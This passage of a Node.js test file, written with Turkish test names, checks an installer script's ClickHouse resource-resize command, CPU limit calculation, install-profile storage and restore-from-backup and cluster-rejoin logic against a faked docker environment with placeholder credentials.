    assert.match(r.stdout, /Yalnız ClickHouse yeniden oluşturuluyor/);
    assert.ok(!fs.existsSync(path.join(b.dir, '.env.qs-resize-bak')), 'yedek dosya kalmamalı');
  });

  it('yalnız install.sh ve .env ile çalışır (yama ile güncellenmiş kurulumda eski paket dosyaları yerinde olmayabilir)', async () => {
    const b = await node();
    for (const rel of ['docker-compose.yml', '.env.example', 'VERSION', 'pipeline', 'scripts', 'cmd', 'uninstall.sh']) fs.rmSync(path.join(b.dir, rel), { recursive: true, force: true });
    const r = await runInstall(b, ['--resize-clickhouse'], bigHost);
    assert.equal(r.code, 0, r.stderr + r.stdout);
    assert.equal(val(b, 'CLICKHOUSE_MEMORY'), '7G');
  });

  it('ayarlanmış değerlere dokunulmaz ve hiçbir şey yeniden oluşturulmaz: başka değer, CLICKHOUSE_LIMITS_AUTO=0, kapasite hedefi', async () => {
    for (const [name, prep, limit, why] of [
      ['ayarlı 5G / 3.0', (b) => { setEnv(b, 'CLICKHOUSE_MEMORY', '5G'); setEnv(b, 'CLICKHOUSE_CPUS', '3.0'); }, '5368709120 3000000000', /elle ayarlanmış/],
      ['sabitlenmiş 4G', (b) => fs.appendFileSync(path.join(b.dir, '.env'), 'CLICKHOUSE_LIMITS_AUTO=0\n'), '4294967296 2000000000', /CLICKHOUSE_LIMITS_AUTO=0/],
      ['kapasite hedefi var', (b) => fs.appendFileSync(path.join(b.dir, '.env'), 'EXPECTED_TPS=5000\n'), '4294967296 2000000000', /kapasite hedefi/],
    ]) {
      const b = await node(prep);
      const before = env(b);
      const r = await runInstall(b, ['--resize-clickhouse'], { ...bigHost, FAKE_DOCKER_CH_LIMIT: limit });
      assert.equal(r.code, 0, `${name}: ${r.stderr}${r.stdout}`);
      assert.equal(env(b), before, `${name}: .env değişmemeli`);
      assert.equal(upCalls(b).length, 0, `${name}: hiçbir konteyner yeniden oluşturulmamalı`);
      assert.match(r.stdout, why, name);
    }
  });

  // R10-4: the second run must not call the value the command itself wrote "hand-tuned".
  it('ikinci çalıştırma: kuralın verdiği değer "elle ayarlanmış" denmez, "zaten doğru" denir; aynı değer başka makinede elle ayarlı sayılır', async () => {
    const b = await node();
    const first = await runInstall(b, ['--resize-clickhouse'], bigHost);
    assert.equal(first.code, 0, first.stderr + first.stdout);
    assert.equal(val(b, 'CLICKHOUSE_MEMORY'), '7G');
    const before = env(b);
    fs.rmSync(path.join(b.dir, '.fake-docker', 'calls.log'), { force: true });
    const second = await runInstall(b, ['--resize-clickhouse'], { ...bigHost, FAKE_DOCKER_CH_LIMIT: '7516192768 6000000000' });
    assert.equal(second.code, 0, second.stderr + second.stdout);
    assert.match(second.stdout, /zaten doğru, yapılacak bir şey yok/);
    assert.doesNotMatch(second.stdout, /elle ayarlanmış/);
    assert.equal(env(b), before);
    assert.equal(upCalls(b).length, 0);
    // the same 7G / 6.0 on a host whose rule gives something else IS a tuned value
    const other = await runInstall(b, ['--resize-clickhouse'], { ...bigHost, FAKE_DOCKER_MEM: '17179869184', FAKE_DOCKER_NCPU: '4', FAKE_DOCKER_CH_LIMIT: '7516192768 6000000000' });
    assert.equal(other.code, 0, other.stderr + other.stdout);
    assert.match(other.stdout, /elle ayarlanmış/);
    assert.doesNotMatch(other.stdout, /zaten doğru/);
  });

  it('elle değiştirilmiş .env, çalışan konteyner ondan farklıysa: konteyner .env\'dekine getirilir (değer değişmez)', async () => {
    const b = await node((x) => setEnv(x, 'CLICKHOUSE_MEMORY', '5G'));
    const r = await runInstall(b, ['--resize-clickhouse'], bigHost); // container still 4G / 2.0
    assert.equal(r.code, 0, r.stderr + r.stdout);
    assert.equal(val(b, 'CLICKHOUSE_MEMORY'), '5G', 'operatörün değeri korunur');
    assert.equal(upCalls(b).length, 1);
  });

  it('küme: diğer kopya etkin değilse / salt okunursa / kuyruk doluysa hiçbir şeye dokunmadan durur ve .env eski haline gelir', async () => {
    for (const [name, rep, re] of [
      ['etkin olmayan kopya', '118\t0\t0\t118\t2', /etkin olmayan kopyası olan tablo 118/],
      ['salt okunur', '118\t3\t0\t0\t2', /salt okunur 3/],
      ['kuyruk', '118\t0\t42\t0\t2', /kuyruğu 42/],
    ]) {
      const b = await node();
      const before = env(b);
      const r = await runInstall(b, ['--resize-clickhouse'], { ...bigHost, FAKE_DOCKER_REPLICAS: rep });
      assert.equal(r.code, 1, `${name}: ${r.stdout}`);
      assert.match(r.stderr, /Diğer kopya sağlıklı değil/, name);
      assert.match(r.stderr, re, name);
      assert.equal(env(b), before, `${name}: .env değişmemeli`);
      assert.equal(upCalls(b).length, 0, `${name}: ClickHouse yeniden oluşturulmamalı`);
      assert.ok(!fs.existsSync(path.join(b.dir, '.env.qs-resize-bak')), 'yedek dosya kalmamalı');
    }
  });

  it('küme: kopyalar sağlıklıysa sırayla çalıştırma uyarısı verilir, ClickHouse yeniden oluşturulur ve kopya eşitlenince "sıradaki düğüm" denir', async () => {
    const b = await node();
    const r = await runInstall(b, ['--resize-clickhouse'], { ...bigHost, FAKE_DOCKER_REPLICAS: '118\t0\t0\t0\t2' });
    assert.equal(r.code, 0, r.stderr + r.stdout);
    assert.match(r.stdout, /BİRER BİRER/);
    assert.match(r.stdout, /Kopya eşitlendi/);
    assert.equal(val(b, 'CLICKHOUSE_MEMORY'), '7G');
    assert.equal(upCalls(b).length, 1);
  });

  // 2.0.140 (clean install, defect 4): a peer stopped seconds ago is still "active" in system.replicas (its Keeper session has not timed out);
  // the command must probe each peer's replication port itself and refuse unless another replica answers right now.
  it('küme: eş system.replicas\'ta etkin görünse de portu yanıt vermiyorsa durur (TR+EN), hiçbir şeye dokunmaz', async () => {
    const b = await node();
    const before = env(b);
    const r = await runInstall(b, ['--resize-clickhouse'], { ...bigHost, FAKE_DOCKER_REPLICAS: '118\t0\t0\t0\t2', FAKE_DOCKER_PEERS_DOWN: '192.0.2.2' });
    assert.equal(r.code, 1, r.stdout);
    assert.match(r.stderr, /Çalışan başka kopya yok/);
    assert.match(r.stderr, /No other replica is answering/);
    assert.match(r.stderr, /192\.0\.2\.2:9009/);
    assert.equal(env(b), before, '.env değişmemeli');
    assert.equal(upCalls(b).length, 0, 'ClickHouse yeniden oluşturulmamalı');
    assert.ok(!fs.existsSync(path.join(b.dir, '.env.qs-resize-bak')), 'yedek dosya kalmamalı');
  });

  it('küme: iki eşten biri yanıt vermiyor ama biri veriyorsa devam eder; Keeper\'dan eş adresi okunamazsa doğrulanamadığı için durur', async () => {
    const b = await node();
    const ok = await runInstall(b, ['--resize-clickhouse'], { ...bigHost, FAKE_DOCKER_REPLICAS: '118\t0\t0\t0\t3', FAKE_DOCKER_PEERS: '192.0.2.2\\t9009\\n10.0.0.3\\t9009', FAKE_DOCKER_PEERS_DOWN: '192.0.2.3' });
    assert.equal(ok.code, 0, ok.stderr + ok.stdout);
    assert.equal(upCalls(b).length, 1);
    const c = await node();
    const bad = await runInstall(c, ['--resize-clickhouse'], { ...bigHost, FAKE_DOCKER_REPLICAS: '118\t0\t0\t0\t2', FAKE_DOCKER_PEERS: '' });
    assert.equal(bad.code, 1, bad.stdout);
    assert.match(bad.stderr, /Eş kopyaların adresi okunamadı/);
    assert.equal(upCalls(c).length, 0);
  });

  it('küme: eş yanıt veriyorsa devam eder (yoklama eşin adresine ve portuna yapılır); tek sunucuda yoklama hiç yapılmaz', async () => {
    const b = await node();
    const r = await runInstall(b, ['--resize-clickhouse'], { ...bigHost, FAKE_DOCKER_REPLICAS: '118\t0\t0\t0\t2' });
    assert.equal(r.code, 0, r.stderr + r.stdout);
    assert.equal(upCalls(b).length, 1);
    assert.match(fs.readFileSync(path.join(b.dir, '.fake-docker', 'peer_probes'), 'utf8'), /192\.0\.2\.2 9009/);
    const one = await node();
    const s = await runInstall(one, ['--resize-clickhouse'], bigHost); // no replicated tables: single server
    assert.equal(s.code, 0, s.stderr + s.stdout);
    assert.ok(!fs.existsSync(path.join(one.dir, '.fake-docker', 'peer_probes')), 'tek sunucuda eş yoklanmaz');
  });

  it('küme: yeniden oluşturmadan sonra kopya eşitlenmezse hata verir ve sonraki düğüme geçilmemesini söyler', async () => {
    const b = await node();
    const r = await runInstall(b, ['--resize-clickhouse', '--timeout', '0'], { ...bigHost, FAKE_DOCKER_REPLICAS: '118\t0\t0\t0\t2', FAKE_DOCKER_REPLICAS_AFTER: '118\t0\t17\t0\t2' });
    assert.equal(r.code, 1);
    assert.match(r.stderr, /SONRAKİ DÜĞÜME GEÇMEYİN/);
    assert.equal(val(b, 'CLICKHOUSE_MEMORY'), '7G', 'yeniden oluşturuldu: .env yeni değerde kalır');
  });

  it('ClickHouse çalışmıyorsa (ya da dış ClickHouse) hiçbir şey yazmadan durur', async () => {
    const b = await node();
    fs.rmSync(path.join(b.dir, '.fake-docker', 'up_clickhouse'));
    const before = env(b);
    const r = await runInstall(b, ['--resize-clickhouse'], bigHost);
    assert.equal(r.code, 1);
    assert.match(r.stderr, /ClickHouse konteyneri bu kurulumda çalışmıyor/);
    assert.equal(env(b), before);
  });

  it('.env yoksa (çalışan kurulum değil) durur', async () => {
    const b = await box(bigHost);
    const r = await runInstall(b, ['--resize-clickhouse']);
    assert.equal(r.code, 1);
    assert.match(r.stderr, /\.env yok/);
  });

  // 2.0.140 start wrapper: an install that came by update has a ClickHouse container without it (ClickHouse 24.3 does not see the container limit on Docker 29
  // / cgroup v2). Unpacking the 2.0.140 bundle puts the new compose file and pipeline/clickhouse/qs-start.sh into the directory.
  const unpackBundle = (b) => {
    fs.copyFileSync(path.join(REPO, 'docker-compose.yml'), path.join(b.dir, 'docker-compose.yml'));
    fs.mkdirSync(path.join(b.dir, 'pipeline/clickhouse'), { recursive: true });
    fs.copyFileSync(path.join(REPO, 'pipeline/clickhouse/qs-start.sh'), path.join(b.dir, 'pipeline/clickhouse/qs-start.sh'));
  };
  const oldContainer = { ...bigHost, FAKE_DOCKER_CH_ENTRYPOINT: '["/entrypoint.sh"]' };

  it('paket açılmış, konteyner sarmalayıcısız: sınırlar zaten doğru olsa da yalnız ClickHouse yeniden oluşturulur; ikinci çalıştırma bir şey yapmaz', async () => {
    const b = await node((x) => { setEnv(x, 'CLICKHOUSE_MEMORY', '7G'); setEnv(x, 'CLICKHOUSE_CPUS', '6.0'); unpackBundle(x); });
    const r = await runInstall(b, ['--resize-clickhouse'], { ...oldContainer, FAKE_DOCKER_CH_LIMIT: '7516192768 6000000000' });
    assert.equal(r.code, 0, r.stderr + r.stdout);
    const ups = upCalls(b);
    assert.equal(ups.length, 1, b.calls());
    assert.match(ups[0], /up -d --no-deps --force-recreate clickhouse$/);
    assert.doesNotMatch(b.calls(), /compose build|down|stop|rm /);
    assert.match(r.stdout, /başlatma sarmalayıcısı/);
    assert.equal(val(b, 'CLICKHOUSE_MEMORY'), '7G', 'değer değişmez');
    const second = await runInstall(b, ['--resize-clickhouse'], { ...oldContainer, FAKE_DOCKER_CH_LIMIT: '7516192768 6000000000' });
    assert.equal(second.code, 0, second.stderr);
    assert.equal(upCalls(b).length, 1, 'yeniden oluşturulan konteynerde sarmalayıcı var: ikinci çalıştırma yeniden oluşturmaz');
  });

  it('konteynerde sarmalayıcı zaten var: sınırlar doğruysa hiçbir şey yeniden oluşturulmaz', async () => {
    const b = await node((x) => { setEnv(x, 'CLICKHOUSE_MEMORY', '7G'); setEnv(x, 'CLICKHOUSE_CPUS', '6.0'); unpackBundle(x); });
    const r = await runInstall(b, ['--resize-clickhouse'], { ...bigHost, FAKE_DOCKER_CH_LIMIT: '7516192768 6000000000' });
    assert.equal(r.code, 0, r.stderr);
    assert.equal(upCalls(b).length, 0, b.calls());
  });

  it('paket açılmamış (compose/sarmalayıcı yok): uyarır, sınır düzeltmesi yine çalışır', async () => {
    const b = await node();
    const r = await runInstall(b, ['--resize-clickhouse'], oldContainer);
    assert.equal(r.code, 0, r.stderr + r.stdout);
    assert.match(r.stderr, /2\.0\.140 paketini bu kurulum dizinine açıp/);
    assert.equal(upCalls(b).length, 1, 'sınır 4G→7G değiştiği için yine yeniden oluşturulur');
  });
});

describe('ClickHouse çekirdek sınırı (kurulum makineye göre)', () => {
  const chCpus = (b) => (b.readEnv().match(/^CLICKHOUSE_CPUS=(.*)$/m) || [])[1];
  const setCpus = (b, v) => fs.writeFileSync(path.join(b.dir, '.env'), b.readEnv().replace(/^CLICKHOUSE_CPUS=.*$/m, `CLICKHOUSE_CPUS=${v}`));
  it('iki çekirdek alım hattına kalır (en az 2)', async () => {
    for (const [ncpu, want] of [['8', '6.0'], ['16', '14.0'], ['3', '2.0'], ['2', '2.0']]) {
      const b = await box({ FAKE_DOCKER_NCPU: ncpu, FAKE_DOCKER_PODMAN: '1' });
      const r = await runInstall(b, ['--yes', '--no-start', ...setPorts(b)]);
      assert.equal(r.code, 0, r.stderr);
      assert.equal(chCpus(b), want, `${ncpu} çekirdek`);
    }
  });
  // 2.0.140 (lab node 1, Dec 9): the rebuild wrote the template's 2.0 back by hand on an 8-core server (a one-year text search ran on 2 cores).
  it('hâlâ şablon varsayılanı (2.0) olan var olan kurulumun sınırı makineye göre yeniden hesaplanır; ayarlı değer, CLICKHOUSE_LIMITS_AUTO=0 ve kapasite hedefi korunur', async () => {
    const b = await box({ FAKE_DOCKER_NCPU: '4' });
    assert.equal((await runInstall(b, ['--yes', '--no-start', ...setPorts(b)])).code, 0);
    assert.equal(chCpus(b), '2.0');
    const again = await runInstall(b, ['--yes', '--no-start', ...setPorts(b)], { FAKE_DOCKER_NCPU: '8', FAKE_DOCKER_PODMAN: '1' });
    assert.equal(again.code, 0, again.stderr);
    assert.equal(chCpus(b), '6.0', 'varsayılan 2.0 makineye göre yeniden hesaplanır');
    for (const [name, prep] of [
      ['ayarlı 3.0', (x) => setCpus(x, '3.0')],
      ['sabitlenmiş 2.0', (x) => fs.appendFileSync(path.join(x.dir, '.env'), 'CLICKHOUSE_LIMITS_AUTO=0\n')],
      ['kapasite hedefi var', (x) => fs.appendFileSync(path.join(x.dir, '.env'), 'EXPECTED_TPS=5000\n')],
    ]) {
      const c = await box({ FAKE_DOCKER_NCPU: '4' });
      assert.equal((await runInstall(c, ['--yes', '--no-start', ...setPorts(c)])).code, 0);
      prep(c);
      const before = chCpus(c);
      const r = await runInstall(c, ['--yes', '--no-start', ...setPorts(c)], { FAKE_DOCKER_NCPU: '16' });
      assert.equal(r.code, 0, r.stderr);
      assert.equal(chCpus(c), before, name);
    }
  });
});

describe('kurulum ayarları PostgreSQL\'de (install_profile) ve yedekten dönüş planı', () => {
  const envOf = (text) => Object.fromEntries(text.split('\n').filter((l) => /^[A-Z][A-Z0-9_]*=/.test(l)).map((l) => [l.slice(0, l.indexOf('=')), l.slice(l.indexOf('=') + 1)]));
  const restoreArgs = ['--restore-from', 'minio', '--restore-endpoint', '10.0.0.9:9400', '--restore-bucket', 'qs-worm'];
  const restoreEnv = { QUBESIGHT_BACKUP_PASSPHRASE: 'yedek-parolasi-123', QS_RESTORE_S3_ACCESS_KEY: 'ak', QS_RESTORE_S3_SECRET_KEY: 'gizli-s3-anahtari' };
  const planFile = (b, lines) => {
    const f = path.join(b.dir, '.fake-plan');
    fs.writeFileSync(f, `${lines.join('\n')}\n`);
    return f;
  };

  it('her başarılı kurulumun sonunda bu sunucunun ayarları control-plane\'e standart girdiyle yazılır (sır yok); yazılamazsa kurulum durmaz', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--progress', '--public-host', '192.0.2.7', ...setPorts(b), '--set', 'TZ=Europe/Berlin']);
    assert.equal(r.code, 0, r.stderr);
    const p = JSON.parse(fs.readFileSync(path.join(b.dir, '.fake-docker', 'install_profile.stdin'), 'utf8'));
    assert.equal(p.public_host, '192.0.2.7');
    assert.equal(p.bind_public, '0.0.0.0');
    assert.equal(p.timezone, 'Europe/Berlin');
    assert.equal(p.tls, 'on');
    assert.deepEqual(p.ports, { ui: b.defaultPorts.UI_PORT, api: b.defaultPorts.API_PORT, syslog: b.defaultPorts.SYSLOG_PORT, kafka: b.defaultPorts.KAFKA_PORT,
      snmp: b.defaultPorts.SNMP_TRAP_PORT, clickhouse_http: b.defaultPorts.CLICKHOUSE_HTTP_PORT, clickhouse_native: b.defaultPorts.CLICKHOUSE_NATIVE_PORT });
    assert.ok(p.profiles.includes('updater') && p.profiles.includes('restore'), p.profiles);
    assert.equal(p.install_dir, fs.realpathSync(b.dir));
    const env = envOf(b.readEnv());
    for (const k of ['BOOTSTRAP_ADMIN_PASSWORD', 'GUARDIUM_SECRET_KEY', 'CLICKHOUSE_PASSWORD', 'INTERNAL_API_TOKEN']) {
      assert.ok(!JSON.stringify(p).includes(env[k]), `${k} kayda girmemeli`);
    }
    assert.match(b.calls(), /exec -T control-plane timeout 60 \.\/control-plane -set-install-profile\n/, 'ayar argüman olarak değil standart girdiyle gider; takılırsa kesilir');
    assert.match(b.calls(), /exec -T control-plane grep -qF -e -set-install-profile \.\/control-plane\n[^\n]*exec -T control-plane timeout 60/, 'önce ikilinin komutu bildiği denetlenir');
    assert.match(r.stdout, /Kurulum ayarları PostgreSQL'e yazıldı/);

    const bad = await box({ FAKE_DOCKER_PROFILE: 'fail' });
    const r2 = await runInstall(bad, ['--yes', ...setPorts(bad)]);
    assert.equal(r2.code, 0, r2.stderr);
    assert.match(r2.stderr, /Kurulum ayarları PostgreSQL'e yazılamadı \(sahte hata\)/);
  });

  it('çalışan control-plane 2.0.4\'ten eskiyse (komutu bilmiyor) kurulum ayarları komutu hiç çalıştırılmaz: eski ikili sunucu kipine düşerdi', async () => {
    const b = await box({ FAKE_DOCKER_PROFILE: 'unsupported' });
    const r = await runInstall(b, ['--yes', ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    assert.match(b.calls(), /grep -qF -e -set-install-profile/);
    assert.doesNotMatch(b.calls(), /control-plane timeout 60 \.\/control-plane -set-install-profile/, 'eski ikilide ikinci bir control-plane açılmamalı');
    assert.ok(!fs.existsSync(path.join(b.dir, '.fake-docker', 'install_profile.stdin')));
    assert.match(r.stdout, /kurulum ayarlarını kaydetmeyi bilmiyor \(2\.0\.4'ten eski\)/);
  });

  it('--restore-from: yedekteki ayarlar verilmeyen seçenekler için .env\'ye yazılır; verilen seçenek kazanır; kaynak sürüm söylenir', async () => {
    const b = await box();
    const [api, syslog, kafka] = await freePorts(3);
    const r = await runInstall(b, ['--yes', '--progress', '--set', `UI_PORT=${b.defaultPorts.UI_PORT}`, ...restoreArgs], {
      ...restoreEnv,
      FAKE_DOCKER_PLAN_FILE: planFile(b, ['QS_PLAN_MODE=standalone', 'QS_PLAN_NODE=', 'QS_SOURCE_VERSION=2.0.4', 'QS_SOURCE_SCHEMA=40', 'QS_KNOWN_SCHEMA=40',
        'QS_PROFILE_QUBESIGHT_PUBLIC_HOST=10.20.30.40', 'QS_PROFILE_UI_PORT=1', `QS_PROFILE_API_PORT=${api}`, `QS_PROFILE_SYSLOG_PORT=${syslog}`,
        `QS_PROFILE_KAFKA_PORT=${kafka}`, 'QS_PROFILE_TZ=Europe/Berlin', 'QS_PROFILE_RESTORE=off', 'QS_PROFILE_BIND_PUBLIC=0.0.0.0', 'QS_PROFILE_GATEWAY_TLS=on']),
    });
    assert.equal(r.code, 0, r.stderr);
    const e = envOf(b.readEnv());
    assert.equal(e.UI_PORT, String(b.defaultPorts.UI_PORT), '--set ile verilen port yedektekinin önüne geçer');
    assert.equal(e.API_PORT, String(api));
    assert.equal(e.SYSLOG_PORT, String(syslog));
    assert.equal(e.KAFKA_PORT, String(kafka));
    assert.equal(e.TZ, 'Europe/Berlin');
    assert.equal(e.QUBESIGHT_PUBLIC_HOST, '10.20.30.40');
    assert.ok(!e.COMPOSE_PROFILES.split(',').includes('restore'), e.COMPOSE_PROFILES);
    assert.match(r.stdout, /Yedeği alan sürüm: 2\.0\.4/);
    assert.match(r.stdout, /Yedekteki kurulum ayarları uygulandı/);
    const result = markers(r.stdout).find((m) => m.startsWith('result '));
    assert.ok(result.includes(`syslog=10.20.30.40:${syslog}`) && result.includes(`kafka=10.20.30.40:${kafka}`), result);
    assert.match(fs.readFileSync(path.join(b.dir, '.fake-docker', 'disaster_plan_args'), 'utf8'), /--plan --source minio .*--host-addrs/);
  });

  it('--restore-from: kaynağın kendi IP\'sine bağlanan dinleme adresi başka bir makineye uygulanmaz; --tls-cert yedekteki "TLS kapalı"nın önüne geçer', async () => {
    const b = await box();
    fs.writeFileSync(path.join(b.dir, 'c.pem'), '-----BEGIN CERTIFICATE-----\nMIIBfake\n-----END CERTIFICATE-----\n');
    fs.writeFileSync(path.join(b.dir, 'k.pem'), '-----BEGIN PRIVATE KEY-----\nMIIBfake\n-----END PRIVATE KEY-----\n');
    const r = await runInstall(b, ['--yes', '--progress', ...setPorts(b), '--tls-cert', path.join(b.dir, 'c.pem'), '--tls-key', path.join(b.dir, 'k.pem'), ...restoreArgs], {
      ...restoreEnv,
      FAKE_DOCKER_PLAN_FILE: planFile(b, ['QS_PLAN_MODE=standalone', 'QS_SOURCE_VERSION=2.0.4', 'QS_SOURCE_SCHEMA=40', 'QS_KNOWN_SCHEMA=40',
        'QS_PROFILE_BIND_PUBLIC=192.0.2.77', 'QS_PROFILE_GATEWAY_TLS=off']),
    });
    assert.equal(r.code, 0, r.stderr);
    const e = envOf(b.readEnv());
    assert.notEqual(e.BIND_PUBLIC, '192.0.2.77', 'bu sunucunun olmayan adrese bağlanılmaz');
    assert.match(r.stderr, /Yedekteki dinleme adresi \(BIND_PUBLIC=192\.0\.2\.77\) bu sunucunun adreslerinden biri değil/);
    assert.notEqual(e.GATEWAY_TLS, 'off', '--tls-cert TLS açık demektir');

    // 0.0.0.0 / 127.0.0.1 are valid on every machine; on restore into the cluster (the same address) the source's address is applied too.
    const b2 = await box();
    const r2 = await runInstall(b2, ['--yes', '--progress', ...setPorts(b2), ...restoreArgs], {
      ...restoreEnv,
      FAKE_DOCKER_PLAN_FILE: planFile(b2, ['QS_PLAN_MODE=standalone', 'QS_SOURCE_VERSION=2.0.4', 'QS_SOURCE_SCHEMA=40', 'QS_KNOWN_SCHEMA=40', 'QS_PROFILE_BIND_PUBLIC=127.0.0.1']),
    });
    assert.equal(r2.code, 0, r2.stderr);
    assert.equal(envOf(b2.readEnv()).BIND_PUBLIC, '127.0.0.1');
    const b3 = await box();
    const r3 = await runInstall(b3, ['--yes', '--progress', ...setPorts(b3), ...restoreArgs], {
      ...restoreEnv,
      FAKE_DOCKER_PLAN_FILE: planFile(b3, ['QS_PLAN_MODE=first', 'QS_PLAN_NODE=lab10', 'QS_PLAN_LAYOUT=install', 'QS_PLAN_PUBKEY_B64=', 'QS_SOURCE_VERSION=2.0.4',
        'QS_SOURCE_SCHEMA=40', 'QS_KNOWN_SCHEMA=40', 'QS_PROFILE_BIND_PUBLIC=192.0.2.78']),
    });
    // On the first returning node the product's SSH key is added (root needed); in a fake environment this step may fail: the listen address was written before it.
    assert.equal(envOf(b3.readEnv()).BIND_PUBLIC, '192.0.2.78', `kümedeki yerine dönüşte uygulanır: ${r3.stderr}`);
  });

  it('tek sunucu dönüşü: ön kapı yedekteki ürün sertifikasını sunmuyorsa onun parmak izi değil ön kapının sunduğu bildirilir; kurulacaksa (kurumsal) yedekteki', async () => {
    const plan = ['QS_PLAN_MODE=standalone', 'QS_SOURCE_VERSION=2.0.4', 'QS_SOURCE_SCHEMA=40', 'QS_KNOWN_SCHEMA=40', 'QS_GUI_FINGERPRINT=AB:CD:EF', 'QS_GUI_CERT_ORIGIN=installer'];
    const b = await box();
    const r = await runInstall(b, ['--yes', '--progress', ...setPorts(b), ...restoreArgs], { ...restoreEnv, FAKE_DOCKER_TLS_FP: '11:22:33', FAKE_DOCKER_PLAN_FILE: planFile(b, plan) });
    assert.equal(r.code, 0, r.stderr);
    let result = markers(r.stdout).find((m) => m.startsWith('result '));
    assert.ok(result.includes('tls_fingerprint=11:22:33') && !result.includes('AB:CD:EF') && !result.includes('tls_source=cluster'), result);
    assert.doesNotMatch(r.stdout, /AB:CD:EF/, 'özet de yedekteki parmak izini söylememeli');

    const b2 = await box();
    const r2 = await runInstall(b2, ['--yes', '--progress', ...setPorts(b2), ...restoreArgs], {
      ...restoreEnv, FAKE_DOCKER_TLS_FP: '11:22:33', FAKE_DOCKER_PLAN_FILE: planFile(b2, [...plan.slice(0, -1), 'QS_GUI_CERT_ORIGIN=custom', 'QS_GUI_CERT_SERVED=1']),
    });
    assert.equal(r2.code, 0, r2.stderr);
    result = markers(r2.stdout).find((m) => m.startsWith('result '));
    assert.ok(result.includes('tls_source=cluster') && result.includes('tls_fingerprint=AB:CD:EF'), result);
  });

  it('yedek bu paketten yeni bir sürümle alınmışsa servisler başlamadan durur ve gereken kurulum paketini söyler', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--progress', ...setPorts(b), ...restoreArgs], {
      ...restoreEnv,
      FAKE_DOCKER_PLAN_RC: '4',
      FAKE_DOCKER_PLAN_FILE: planFile(b, ['QS_PLAN_MODE=standalone', 'QS_SOURCE_VERSION=2.0.9', 'QS_SOURCE_SCHEMA=41', 'QS_KNOWN_SCHEMA=40',
        'QS_PLAN_BLOCKED=schema_newer', 'QS_REQUIRED_VERSION=2.0.9']),
    });
    assert.equal(r.code, 1);
    assert.match(r.stderr, /yedeğin şema sürümü 41, bu paketin bildiği en yeni şema 40\): en az 2\.0\.9 sürümünün kurulum paketi gerekir/);
    assert.ok(stageLines(r.stdout).some((l) => l.startsWith('restore_plan fail')), r.stdout);
    assert.doesNotMatch(b.calls(), /compose up /, 'hiçbir servis başlamamalı');
    assert.ok(!fs.existsSync(path.join(b.dir, '.fake-docker', 'disaster_restore_args')), 'ayarlar yüklenmemeli');
  });

  it('kümeye geri katılım: sonuç satırı düğümü, log girişi adreslerini ve kümenin GUI sertifikasını taşır; özet kümeden eşitlendiğini söyler', async () => {
    const b = await box();
    const [syslog] = await freePorts(1);
    const ports = { ...b.defaultPorts };
    delete ports.SYSLOG_PORT;
    const r = await runInstall(b, ['--yes', '--progress', '--public-host', '192.0.2.41', ...Object.entries(ports).flatMap(([k, v]) => ['--set', `${k}=${v}`]), ...restoreArgs], {
      ...restoreEnv,
      FAKE_DOCKER_PLAN_FILE: planFile(b, ['QS_PLAN_MODE=rejoin', 'QS_PLAN_NODE=node-1', 'QS_PLAN_LAYOUT=install', 'QS_PLAN_ROLE=full', 'QS_PLAN_PUBKEY_B64=',
        'QS_SOURCE_VERSION=2.0.4', 'QS_SOURCE_SCHEMA=40', 'QS_KNOWN_SCHEMA=40', 'QS_GUI_FINGERPRINT=AB:CD:EF', `QS_PROFILE_SYSLOG_PORT=${syslog}`,
        'QS_PROFILE_QUBESIGHT_PUBLIC_HOST=10.20.30.99']),
    });
    assert.equal(r.code, 0, r.stderr);
    const result = markers(r.stdout).find((m) => m.startsWith('result '));
    for (const want of ['cluster_node=node-1', `syslog=192.0.2.41:${syslog}`, `kafka=192.0.2.41:${b.defaultPorts.KAFKA_PORT}`, `snmp=192.0.2.41:${b.defaultPorts.SNMP_TRAP_PORT}/udp`,
      'tls=on', 'tls_fingerprint=AB:CD:EF', `ui_url=https://192.0.2.41:${b.defaultPorts.UI_PORT}`]) {
      assert.ok(result.includes(want), `${want}: ${result}`);
    }
    assert.match(r.stdout, /kümede node-1 olarak kendi yerine katıldı/);
    assert.match(r.stdout, /lider değişmedi, hiçbir veri kaybolmadı/);
    assert.equal(envOf(b.readEnv()).QUBESIGHT_PUBLIC_HOST, '192.0.2.41', '--public-host yedektekinin önüne geçer');
    assert.doesNotMatch(b.calls(), /-set-install-profile|-disaster-restore --yes/, 'geri katılımda veri kümeden gelir');
  });

  // The rejoin output of the control-plane CLI is relayed as the cluster_rejoin job detail with its [cluster] prefix removed; an older image prints [küme] and must work too.
  for (const [label, env] of [['current [cluster] prefix', {}], ['older [küme] prefix', { FAKE_DOCKER_OLD_CLI: '1' }]]) {
    it(`rejoin lines are relayed as job detail without the prefix (${label})`, async () => {
      const b = await box();
      const ports = { ...b.defaultPorts };
      delete ports.SYSLOG_PORT;
      const r = await runInstall(b, ['--yes', '--progress', '--public-host', '192.0.2.41', ...Object.entries(ports).flatMap(([k, v]) => ['--set', `${k}=${v}`]), ...restoreArgs], {
        ...restoreEnv, ...env,
        FAKE_DOCKER_PLAN_FILE: planFile(b, ['QS_PLAN_MODE=rejoin', 'QS_PLAN_NODE=node-1', 'QS_PLAN_LAYOUT=install', 'QS_PLAN_ROLE=full', 'QS_PLAN_PUBKEY_B64=',
          'QS_SOURCE_VERSION=2.0.4', 'QS_SOURCE_SCHEMA=40', 'QS_KNOWN_SCHEMA=40']),
      });
      assert.equal(r.code, 0, r.stderr);
      const details = r.stdout.split('\n').filter((l) => l.startsWith('##QS detail cluster_rejoin '));
      assert.equal(details.length, 2, r.stdout);
      assert.ok(details.every((l) => !/\[(küme|cluster)\]/.test(l)), details.join('\n'));
    });
  }
});

// SEC-02 #12: the product SSH key from the backup is written to the root account only as a single-line, strictly formatted OpenSSH public key.
// The function in install.sh is extracted as is and run with a fake root home directory (small functions instead of getent/warn/info).
describe('authorize_product_key (SEC-02 #12)', () => {
  const src = fs.readFileSync(path.join(REPO, 'install.sh'), 'utf8');
  const fn = src.match(/^authorize_product_key\(\) \{\n[\s\S]*?\n\}\n/m)?.[0];
  const tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), 'qs-akey-'));
  const run = (home, pub) => spawnSync('bash', ['-c', `set -euo pipefail
QS_MSG_LANG=tr
L() { if [ "$QS_MSG_LANG" = tr ]; then printf '%s' "$1"; else printf '%s' "$2"; fi; }
warn() { printf 'WARN %s\\n' "$*"; }
info() { printf 'INFO %s\\n' "$*"; }
